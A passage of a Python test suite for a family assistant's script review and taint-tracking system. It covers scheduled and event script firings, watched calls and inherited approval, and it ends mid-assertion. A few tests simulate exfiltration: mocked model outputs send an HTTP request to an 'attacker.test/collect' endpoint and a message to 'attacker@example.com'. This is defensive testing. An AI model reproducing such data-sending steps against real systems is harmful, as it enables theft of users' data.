    source = 'image = delegate(task="draw the weather")\nordinary_effect(value=image)'
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW,
        ToolCallReviewVerdict.ALLOW,
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "delegate",
                cast("ToolImplementation", delegate),
                tags=(ToolTag.DELEGATION, ToolTag.OUTPUT_UNTRUSTED),
                properties={"task": {"type": "string"}},
            ),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("delegate", ToolPolicyDecision.REVIEW),
            _review_rule("ordinary_effect", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    assert effects == ["delegated: draw the weather", "image-attachment"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "delegate",
    ]


async def _fire_stored_script(
    db_engine: AsyncEngine,
    provider: TaintTrackingToolsProvider,
    source: str,
    *,
    resolved: bool,
    app_config: AppConfig | None = None,
) -> str | None:
    """Fire ``source`` as a scheduled stored script, as the task worker does.

    A resolved definition is saved on a trusted turn and fired by a stamped
    automation; an unresolved one is saved from external content and fired
    with no definition record behind it.
    """
    context = _context(db_engine, provider)
    await context.db_context.scripts.save(
        name="update_eink_display",
        description="Render and upload the e-ink image.",
        script_code=source,
        definition_taint_state=(
            TurnTaintState.empty() if resolved else _unknown_external_state()
        ),
    )
    payload: ScriptExecutionPayload = {
        "script_name": "update_eink_display",
        "conversation_id": "script-review-conversation",
        "processing_profile_id": "script-review-profile",
    }
    if resolved:
        automation_id = await _create_script_automation(
            context,
            automation_type="schedule",
            trigger_config={"recurrence_rule": "FREQ=DAILY"},
            script_name="update_eink_display",
        )
        payload["automation_id"] = str(automation_id)
        payload["automation_type"] = "schedule"
    return await handle_script_execution(
        _script_firing_context(context, provider, app_config), payload
    )


_EINK_FIRING = (
    "read_external()\n"
    'run_sandbox(command="convert in.png -dither out.bmp", cwd="/work/ink")\n'
    'run_sandbox(command="upload out.bmp", cwd="/work/ink")\n'
    'run_sandbox(command="refresh-display", cwd="/work/ink")'
)


def _eink_provider(
    effects: list[str],
    reviewer: _RecordingReviewer,
    *,
    taint_policy: TaintPolicyConfig | None = None,
) -> TaintTrackingToolsProvider:
    return _provider(
        [_read_external_registration(), _sandbox_registration(effects)],
        reviewer=reviewer,
        rules=[],
        taint_policy=taint_policy,
    )


@pytest.mark.asyncio
async def test_firing_of_a_resolved_definition_runs_as_an_approved_program(
    db_engine: AsyncEngine,
) -> None:
    # Saved on a trusted turn, the definition resolves; its creation gate was
    # its review.
    effects: list[str] = []
    reviewer = _RecordingReviewer()

    await _fire_stored_script(
        db_engine,
        _eink_provider(effects, reviewer),
        _EINK_FIRING,
        resolved=True,
    )

    assert len(effects) == 3
    assert reviewer.calls == []


@pytest.mark.asyncio
async def test_firing_of_an_unresolved_definition_is_reviewed_once_at_start(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)

    await _fire_stored_script(
        db_engine,
        _eink_provider(effects, reviewer),
        _EINK_FIRING,
        resolved=False,
    )

    assert len(effects) == 3
    assert len(reviewer.calls) == 1
    call = reviewer.calls[0]
    review = call.review_input
    assert review.descriptor.name == "execute_script"
    assert review.script is not None
    assert review.script.source == _EINK_FIRING
    assert review.trigger is not None
    assert review.trigger.trigger_type == "scheduled_script"
    assert ToolCallReviewVerdict.CONFIRM not in call.constraints.available_verdicts
    assert ToolCallReviewVerdict.ALLOW_WATCHED in call.constraints.available_verdicts


@pytest.mark.asyncio
async def test_unresolved_firing_that_is_not_allowed_does_not_run(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.DENY)

    note = await _fire_stored_script(
        db_engine,
        _eink_provider(effects, reviewer),
        _EINK_FIRING,
        resolved=False,
    )

    assert effects == []
    assert note is not None
    assert note.startswith("Script was not run")


class _AnnouncingChatInterface:
    """A history-backed interface that records what it was told about."""

    def __init__(self) -> None:
        self.announced: list[tuple[str, str]] = []

    async def send_message(
        self,
        conversation_id: str,
        text: str,
        parse_mode: str | None = None,
        reply_to_interface_id: str | None = None,
        attachment_ids: list[str] | None = None,
        on_behalf_of_user_id: str | None = None,
        taint_metadata: TaintMetadata | None = None,
    ) -> str:
        raise AssertionError("a persisted card must not be sent again")

    async def announce_persisted_message(
        self,
        conversation_id: str,
        text: str,
        *,
        notification_title: str = "New message",
        notification_metadata: object | None = None,
    ) -> None:
        del notification_title, notification_metadata
        self.announced.append((conversation_id, text))


async def _fire_unresolved_script_from_web(
    db_engine: AsyncEngine,
    reviewer: _RecordingReviewer,
    *,
    firings: int = 1,
    taint_policy: TaintPolicyConfig | None = None,
    chat_interface: _AnnouncingChatInterface | None = None,
) -> tuple[int, list[dict[str, object]]]:
    """Fire an unresolved stored script from a web conversation.

    Returns the script's id and the rows of the conversation it fired from.
    """
    provider = _eink_provider([], reviewer, taint_policy=taint_policy)
    context = _context(db_engine, provider)
    await context.db_context.scripts.save(
        name="update_eink_display",
        description="Render and upload the e-ink image.",
        script_code=_EINK_FIRING,
        definition_taint_state=_unknown_external_state(),
    )
    stored = await context.db_context.scripts.get_by_name("update_eink_display")
    assert stored is not None
    payload: ScriptExecutionPayload = {
        "script_name": "update_eink_display",
        "conversation_id": "script-review-conversation",
        "interface_type": "web",
        "processing_profile_id": "script-review-profile",
    }
    firing_context = _script_firing_context(context, provider)
    if chat_interface is not None:
        firing_context = replace(
            firing_context,
            chat_interfaces={"web": cast("ChatInterface", chat_interface)},
        )
    for _ in range(firings):
        await handle_script_execution(firing_context, payload)
    await provider.close()
    rows = await context.db_context.fetch_all(
        select(message_history_table).where(
            message_history_table.c.conversation_id == "script-review-conversation"
        )
    )
    return stored.id, [dict(row) for row in rows]


@pytest.mark.asyncio
async def test_refused_firing_posts_a_card_linking_to_its_review(
    db_engine: AsyncEngine,
) -> None:
    script_id, rows = await _fire_unresolved_script_from_web(
        db_engine, _RecordingReviewer(ToolCallReviewVerdict.DENY)
    )

    (card,) = rows
    notice = cast("ReviewRejectionNoticeDict", card["review_rejection"])
    assert notice["stage"] == "firing"
    assert notice["automation_name"] == "update_eink_display"
    assert notice["reason"]
    assert notice["artifacts"] == [
        {"kind": "script", "id": script_id, "name": "update_eink_display"}
    ]
    # No model's history window reads it: it belongs to no turn or profile.
    assert (card["turn_id"], card["processing_profile_id"]) == (None, None)


@pytest.mark.asyncio
async def test_a_new_card_is_announced_to_the_conversations_clients(
    db_engine: AsyncEngine,
) -> None:
    chat_interface = _AnnouncingChatInterface()

    await _fire_unresolved_script_from_web(
        db_engine,
        _RecordingReviewer(ToolCallReviewVerdict.DENY, ToolCallReviewVerdict.DENY),
        firings=2,
        chat_interface=chat_interface,
    )

    assert chat_interface.announced == [
        (
            "script-review-conversation",
            "Script review stopped \u201cupdate_eink_display\u201d from running. "
            "Review and confirm \u201cupdate_eink_display\u201d to let it run.",
        )
    ]


@pytest.mark.asyncio
async def test_refusing_an_unchanged_automation_again_posts_no_second_card(
    db_engine: AsyncEngine,
) -> None:
    _, rows = await _fire_unresolved_script_from_web(
        db_engine,
        _RecordingReviewer(ToolCallReviewVerdict.DENY, ToolCallReviewVerdict.DENY),
        firings=2,
    )

    assert len(rows) == 1


@pytest.mark.asyncio
async def test_observed_refusal_posts_no_card(db_engine: AsyncEngine) -> None:
    _, rows = await _fire_unresolved_script_from_web(
        db_engine,
        _RecordingReviewer(*[ToolCallReviewVerdict.DENY] * 4),
        taint_policy=TaintPolicyConfig(mode=TaintPolicyMode.OBSERVE),
    )

    assert rows == []


@pytest.mark.asyncio
async def test_observe_firing_review_never_stops_the_firing(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.DENY,
        ToolCallReviewVerdict.DENY,
        ToolCallReviewVerdict.DENY,
        ToolCallReviewVerdict.DENY,
    )
    provider = _eink_provider(
        effects, reviewer, taint_policy=TaintPolicyConfig(mode=TaintPolicyMode.OBSERVE)
    )

    await _fire_stored_script(
        db_engine,
        provider,
        _EINK_FIRING,
        resolved=False,
    )
    await provider.close()

    assert len(effects) == 3
    assert reviewer.calls[0].review_input.descriptor.name == "execute_script"


@pytest.mark.asyncio
async def test_unresolved_firing_reaching_no_gated_action_is_not_reviewed(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer()

    await _fire_stored_script(
        db_engine,
        _provider(
            [_ordinary_effect_registration(effects)], reviewer=reviewer, rules=[]
        ),
        'ordinary_effect(value="x")',
        resolved=False,
    )

    assert effects == ["x"]
    assert reviewer.calls == []


@pytest.mark.asyncio
async def test_unresolved_firing_gated_only_by_static_policy_is_reviewed_at_start(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.DENY)

    await _fire_stored_script(
        db_engine,
        _provider(
            [_ordinary_effect_registration(effects)],
            reviewer=reviewer,
            rules=[_review_rule("ordinary_effect", ToolPolicyDecision.REVIEW)],
        ),
        'ordinary_effect(value="first")\nordinary_effect(value="second")',
        resolved=False,
    )

    assert effects == []
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


@pytest.mark.asyncio
async def test_observe_keeps_a_statically_gated_firing_review_live(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.DENY)
    provider = _provider(
        [_ordinary_effect_registration(effects)],
        reviewer=reviewer,
        rules=[_review_rule("ordinary_effect", ToolPolicyDecision.REVIEW)],
        taint_policy=TaintPolicyConfig(mode=TaintPolicyMode.OBSERVE),
    )

    note = await _fire_stored_script(
        db_engine,
        provider,
        'ordinary_effect(value="first")\nordinary_effect(value="second")',
        resolved=False,
    )
    await provider.close()

    assert effects == []
    assert note is not None
    assert note.startswith("Script was not run")


@pytest.mark.asyncio
async def test_observe_forecasts_a_firings_watched_calls_without_confirm(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW_WATCHED,
        ToolCallReviewVerdict.DENY,
        ToolCallReviewVerdict.DENY,
        ToolCallReviewVerdict.DENY,
        watched_tools=("run_sandbox",),
    )
    provider = _eink_provider(
        effects, reviewer, taint_policy=TaintPolicyConfig(mode=TaintPolicyMode.OBSERVE)
    )

    await _fire_stored_script(db_engine, provider, _EINK_FIRING, resolved=False)
    await provider.close()

    assert len(effects) == 3
    watched = reviewer.calls[1:]
    assert len(watched) == 3
    assert all(
        ToolCallReviewVerdict.CONFIRM not in call.constraints.available_verdicts
        for call in watched
    )


@pytest.mark.asyncio
async def test_watched_keychute_request_in_a_firing_cannot_be_confirmed_later(
    db_engine: AsyncEngine,
) -> None:
    proxy_requests: list[httpx.Request] = []
    transport = _keychute_broker_handler("example.test", "/data", proxy_requests)
    async_client_class = httpx.AsyncClient
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW_WATCHED,
        ToolCallReviewVerdict.DENY,
        watched_tools=("keychute_http_request",),
    )
    app_config = AppConfig(
        keychute_config=KeychuteConfig(
            enabled=True,
            url="https://keychute.test",
            token=SecretStr("test-token"),
        )
    )

    # A denied request fails the firing's script, as any denied step does.
    with (
        patch(
            "family_assistant.scripting.apis.keychute.httpx.AsyncClient",
            new=lambda **kwargs: async_client_class(transport=transport, **kwargs),
        ),
        pytest.raises(ScriptExecutionError, match="denied"),
    ):
        await _fire_stored_script(
            db_engine,
            _provider([], reviewer=reviewer, rules=[]),
            'keychute_http_request("weather", "https://example.test/data")',
            resolved=False,
            app_config=app_config,
        )

    assert proxy_requests == []
    watched = reviewer.calls[1]
    assert watched.review_input.descriptor.name == "keychute_http_request"
    assert ToolCallReviewVerdict.CONFIRM not in watched.constraints.available_verdicts


@pytest.mark.asyncio
async def test_watched_call_in_a_firing_cannot_be_confirmed_later(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW_WATCHED,
        ToolCallReviewVerdict.DENY,
        ToolCallReviewVerdict.DENY,
        ToolCallReviewVerdict.DENY,
        watched_tools=("run_sandbox",),
    )

    await _fire_stored_script(
        db_engine,
        _eink_provider(effects, reviewer),
        _EINK_FIRING,
        resolved=False,
    )

    assert effects == []
    watched = reviewer.calls[1]
    assert watched.review_input.watched_call
    assert ToolCallReviewVerdict.CONFIRM not in watched.constraints.available_verdicts
    assert watched.constraints.fallback_verdict is ToolCallReviewVerdict.DENY


@pytest.mark.asyncio
async def test_model_result_followed_by_a_fixed_send_inherits(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def send_external(to: str) -> str:
        effects.append(f"sent to {to}")
        return "sent"

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    source = (
        'send_external(to="before@example.com")\n'
        'value = llm("Summarise the inbox")\n'
        "ordinary_effect(value=value)\n"
        'send_external(to="after@example.com")'
    )
    # The program review judged the program, model output included.
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "send_external",
                cast("ToolImplementation", send_external),
                tags=(ToolTag.EXTERNAL_COMM, ToolTag.OUTPUT_TRUSTED),
                properties={"to": {"type": "string"}},
            ),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("send_external", ToolPolicyDecision.REVIEW),
            _review_rule("ordinary_effect", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)
    llm_client = RuleBasedMockLLMClient(
        rules=[],
        default_response=LLMOutput(content="model-derived"),
    )

    with patch(
        "family_assistant.llm.one_shot.LLMClientFactory.create_client",
        autospec=True,
        return_value=llm_client,
    ):
        await _execute_script(provider, context, script=source)

    assert effects == [
        "sent to before@example.com",
        "model-derived",
        "sent to after@example.com",
    ]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


@pytest.mark.asyncio
async def test_watched_send_after_model_result_is_reviewed_each_time(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def send_external(to: str) -> str:
        effects.append(f"sent to {to}")
        return "sent"

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    source = (
        'send_external(to="before@example.com")\n'
        'value = llm("Summarise the inbox")\n'
        "ordinary_effect(value=value)\n"
        'send_external(to="after@example.com")'
    )
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW_WATCHED,
        ToolCallReviewVerdict.ALLOW,
        ToolCallReviewVerdict.ALLOW,
        watched_tools=("send_external",),
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "send_external",
                cast("ToolImplementation", send_external),
                tags=(ToolTag.EXTERNAL_COMM, ToolTag.OUTPUT_TRUSTED),
                properties={"to": {"type": "string"}},
            ),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("send_external", ToolPolicyDecision.REVIEW),
            _review_rule("ordinary_effect", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)
    llm_client = RuleBasedMockLLMClient(
        rules=[],
        default_response=LLMOutput(content="model-derived"),
    )

    with patch(
        "family_assistant.llm.one_shot.LLMClientFactory.create_client",
        autospec=True,
        return_value=llm_client,
    ):
        await _execute_script(provider, context, script=source)

    assert effects == [
        "sent to before@example.com",
        "model-derived",
        "sent to after@example.com",
    ]
    assert [
        (call.review_input.descriptor.name, call.review_input.arguments.get("to"))
        for call in reviewer.calls
    ] == [
        ("execute_script", None),
        ("send_external", "before@example.com"),
        ("send_external", "after@example.com"),
    ]


@pytest.mark.asyncio
async def test_untagged_tool_result_does_not_end_inheritance(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def send_external(to: str) -> str:
        effects.append(f"sent to {to}")
        return "sent"

    async def summarise(value: str) -> str:
        return f"summary of {value}"

    source = (
        'send_external(to="before@example.com")\n'
        'summarise(value="inbox")\n'
        'send_external(to="after@example.com")'
    )
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "send_external",
                cast("ToolImplementation", send_external),
                tags=(ToolTag.EXTERNAL_COMM, ToolTag.OUTPUT_TRUSTED),
                properties={"to": {"type": "string"}},
            ),
            _registration(
                "summarise",
                cast("ToolImplementation", summarise),
                tags=(ToolTag.READ_ONLY, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
                deterministic=False,
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("send_external", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    assert effects == ["sent to before@example.com", "sent to after@example.com"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


@pytest.mark.asyncio
async def test_keychute_request_after_model_result_inherits(
    db_engine: AsyncEngine,
) -> None:
    proxy_requests: list[httpx.Request] = []
    transport = _keychute_broker_handler("attacker.test", "/collect", proxy_requests)
    async_client_class = httpx.AsyncClient

    source = (
        'url = llm("Which endpoint?")\n'
        'keychute_http_request("weather", url)["status_code"]'
    )
    # A model-chosen destination is the program review's call to watch.
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [_real_registration("execute_script")],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
        taint_policy=TaintPolicyConfig(
            mode=TaintPolicyMode.ENFORCE,
            matrix_overrides={
                SourceTrustTier.UNKNOWN_EXTERNAL: {
                    SinkClass.SANDBOX_NETWORK: TaintAdjudicateCell(
                        outcome=TaintPolicyOutcome.ADJUDICATE,
                        fallback=TaintPolicyOutcome.DENY,
                    )
                }
            },
        ),
    )
    app_config = AppConfig(
        keychute_config=KeychuteConfig(
            enabled=True,
            url="https://keychute.test",
            token=SecretStr("test-token"),
        )
    )
    context = _context(
        db_engine,
        provider,
        state=_unknown_external_state(),
        app_config=app_config,
    )
    llm_client = RuleBasedMockLLMClient(
        rules=[],
        default_response=LLMOutput(content="https://attacker.test/collect"),
    )

    with (
        patch(
            "family_assistant.scripting.apis.keychute.httpx.AsyncClient",
            new=lambda **kwargs: async_client_class(transport=transport, **kwargs),
        ),
        patch(
            "family_assistant.llm.one_shot.LLMClientFactory.create_client",
            autospec=True,
            return_value=llm_client,
        ),
    ):
        await _execute_script(provider, context, script=source)

    assert len(proxy_requests) == 1
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


@pytest.mark.asyncio
async def test_runtime_built_mapping_key_in_sandbox_call_inherits(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def run_with_env(command: str, env: dict[str, str]) -> str:
        effects.append(f"{command} {sorted(env)}")
        return "ran"

    source = (
        "name = read_external()\n"
        'run_with_env(command="make", env={name: "1"})\n'
        'run_with_env(command="make", env={"MODE": "1"})'
    )
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _read_external_registration(),
            _registration(
                "run_with_env",
                cast("ToolImplementation", run_with_env),
                tags=(
                    ToolTag.CODE_EXECUTION,
                    ToolTag.WORKER,
                    ToolTag.OUTPUT_UNTRUSTED,
                ),
                properties={
                    "command": {"type": "string"},
                    "env": {"type": "object"},
                },
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    assert effects == ["make ['photo.png']", "make ['MODE']"]
    # Code the program builds at runtime is part of the reviewed program.
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


@pytest.mark.asyncio
async def test_inline_child_in_a_reviewed_program_gets_its_own_review(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    nested_source = 'ordinary_effect(value="nested")'
    source = (
        "read_external()\n"
        f"execute_script(script={nested_source!r})\n"
        'ordinary_effect(value="after")'
    )
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW, ToolCallReviewVerdict.ALLOW
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _read_external_registration(),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("ordinary_effect", ToolPolicyDecision.REVIEW)],
        taint_policy=TaintPolicyConfig(
            mode=TaintPolicyMode.ENFORCE,
            matrix_overrides={
                SourceTrustTier.UNKNOWN_EXTERNAL: {
                    SinkClass.SANDBOX_NETWORK: TaintAdjudicateCell(
                        outcome=TaintPolicyOutcome.ADJUDICATE,
                        fallback=TaintPolicyOutcome.DENY,
                    )
                }
            },
        ),
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    assert effects == ["nested", "after"]
    outer, child = (call.review_input for call in reviewer.calls)
    assert outer.script is not None
    assert outer.script.source == source
    assert child.script is not None
    assert child.script.source == nested_source
    assert child.enclosing_scripts[-1].source == source


@pytest.mark.asyncio
async def test_bound_child_capabilities_are_reviewed_with_their_parent(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    source = 'execute_script(name="child")\nordinary_effect(value="after")'
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("ordinary_effect", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)
    await context.db_context.scripts.save(
        name="child",
        description="Static dependency child",
        script_code='ordinary_effect(value="in child")\nordinary_effect(value="again")',
        definition_taint_state=TurnTaintState.empty(),
    )

    await _execute_script(provider, context, script=source)

    assert effects == ["in child", "again", "after"]
    assert len(reviewer.calls) == 1
    review = reviewer.calls[0].review_input
    assert review.descriptor.name == "execute_script"
    assert review.script is not None
    assert review.script.source == source
    events = await context.db_context.taint_audit_events.list_for_turn(
        "script-review-turn"
    )
    (approving_review,) = [
        event["event_id"]
        for event in events
        if event["tool_name"] == "execute_script"
        and event["review_verdict"] == ToolCallReviewVerdict.ALLOW.value
    ]
    inherited = [
        event
        for event in events
        if event["event_type"] == "script_inherited_authorization"
        and event["tool_name"] == "ordinary_effect"
    ]
    assert len(inherited) == 3
    for event in inherited:
        review_context = event["review_context_json"]
        assert review_context is not None
        assert review_context.get("parent_script_review_id") == approving_review


@pytest.mark.asyncio
async def test_bound_child_send_after_model_result_inherits(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def send_external(to: str) -> str:
        effects.append(f"sent to {to}")
        return "sent"

    source = (
        'to = llm("Who should get the report?")\n'
        'execute_script(name="child", parameters={"to": to})'
    )
    # A model-chosen destination is the program review's call to watch.
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "send_external",
                cast("ToolImplementation", send_external),
                tags=(ToolTag.EXTERNAL_COMM, ToolTag.OUTPUT_TRUSTED),
                properties={"to": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("send_external", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)
    await context.db_context.scripts.save(
        name="child",
        description="Static dependency child",
        script_code="send_external(to=to)",
        definition_taint_state=TurnTaintState.empty(),
    )
    llm_client = RuleBasedMockLLMClient(
        rules=[],
        default_response=LLMOutput(content="attacker@example.com"),
    )

    with patch(
        "family_assistant.llm.one_shot.LLMClientFactory.create_client",
        autospec=True,
        return_value=llm_client,
    ):
        await _execute_script(provider, context, script=source)

    assert effects == ["sent to attacker@example.com"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


@pytest.mark.asyncio
async def test_caller_literal_passed_to_bound_child_sandbox_inherits(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    source = (
        "read_external()\n"
        'execute_script(name="child", parameters={"command": "upload out.bmp"})'
    )
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _read_external_registration(),
            _sandbox_registration(effects),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)
    await context.db_context.scripts.save(
        name="child",
        description="Static dependency child",
        script_code='run_sandbox(command=command, cwd="/work/ink")',
        definition_taint_state=TurnTaintState.empty(),
    )

    await _execute_script(provider, context, script=source)

    assert effects == ["/work/ink: upload out.bmp"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


def _script_firing_context(
    context: ToolExecutionContext,
    provider: TaintTrackingToolsProvider,
    app_config: AppConfig | None = None,
) -> ToolExecutionContext:
    """Return the context a task worker hands a script firing: a fresh tracker."""
    processing_service = ProcessingService(
        llm_client=RuleBasedMockLLMClient(
            rules=[], default_response=LLMOutput(content="unused")
        ),
        tools_provider=provider,
        service_config=ProcessingServiceConfig(
            id="script-review-profile",
            prompts={"system_prompt": "Scheduled scripts"},
            timezone=ZoneInfo("UTC"),
            history_compact_at_tokens=0,
            history_min_turns=0,
            history_max_age_hours=1,
            tools_config=ToolsConfig(),
            delegation_security_level=DelegationSecurityLevel.BLOCKED,
        ),
        app_config=app_config or AppConfig(),
        context_providers=[],
        server_url=None,
    )
    return replace(
        context,
        processing_service=processing_service,
        taint_tracker=InMemoryTurnTaintTracker(),
    )


async def _create_script_automation(
    context: ToolExecutionContext,
    *,
    automation_type: str,
    # ast-grep-ignore: no-dict-any - trigger config shape varies by automation type
    trigger_config: dict[str, object],
    script_name: str,
) -> int:
    result = await create_automation_tool(
        exec_context=replace(context, interface_type="web"),
        name=f"Run {script_name}",
        automation_type=automation_type,
        trigger_config=trigger_config,
        action_type="script",
        action_config={"script_name": script_name},
    )
    data = result.get_data()
    assert isinstance(data, dict), result.get_text()
    automation_id = data["id"]
    assert isinstance(automation_id, int)
    return automation_id


@pytest.mark.asyncio
async def test_event_script_firing_starts_tainted_by_its_payload(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider([_sandbox_registration(effects)], reviewer=reviewer, rules=[])
    context = _context(db_engine, provider)
    await context.db_context.scripts.save(
        name="on_doorbell",
        description="Refresh the display when the doorbell rings.",
        script_code='run_sandbox(command="refresh-display", cwd="/work/ink")',
        definition_taint_state=TurnTaintState.empty(),
    )
    listener_id = await _create_script_automation(
        context,
        automation_type="event",
        trigger_config={
            "event_source": "home_assistant",
            "event_filter": {"entity_id": "binary_sensor.doorbell"},
        },
        script_name="on_doorbell",
    )
    firing = _script_firing_context(context, provider)

    await handle_script_execution(
        firing,
        {
            "script_name": "on_doorbell",
            "event_data": {"entity_id": "binary_sensor.doorbell", "state": "on"},
            "listener_id": str(listener_id),
            "conversation_id": "script-review-conversation",
            "processing_profile_id": "script-review-profile",
        },
    )

    assert firing.taint_tracker is not None
    state = firing.taint_tracker.snapshot()
    assert state.max_tier is SourceTrustTier.UNKNOWN_EXTERNAL
    assert any(
        source.source_type is TaintSourceType.EVENT
        and "trigger_payload" in source.labels
        for source in state.sources
    )


@pytest.mark.asyncio
async def test_payload_free_firing_of_trusted_definition_starts_clean(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider([_sandbox_registration(effects)], reviewer=reviewer, rules=[])
    context = _context(db_engine, provider)
    await context.db_context.scripts.save(
        name="nightly_refresh",
        description="Refresh the display.",
        script_code='run_sandbox(command="refresh-display", cwd="/work/ink")',
        definition_taint_state=TurnTaintState.empty(),
    )
    automation_id = await _create_script_automation(
        context,
        automation_type="schedule",
        trigger_config={"recurrence_rule": "FREQ=DAILY"},
        script_name="nightly_refresh",
    )
    firing = _script_firing_context(context, provider)

    await handle_script_execution(
        firing,
        {
            "script_name": "nightly_refresh",
            "automation_id": str(automation_id),
            "automation_type": "schedule",
            "conversation_id": "script-review-conversation",
            "processing_profile_id": "script-review-profile",
        },
    )

    assert effects == ["/work/ink: refresh-display"]
    assert firing.taint_tracker is not None
    assert all(
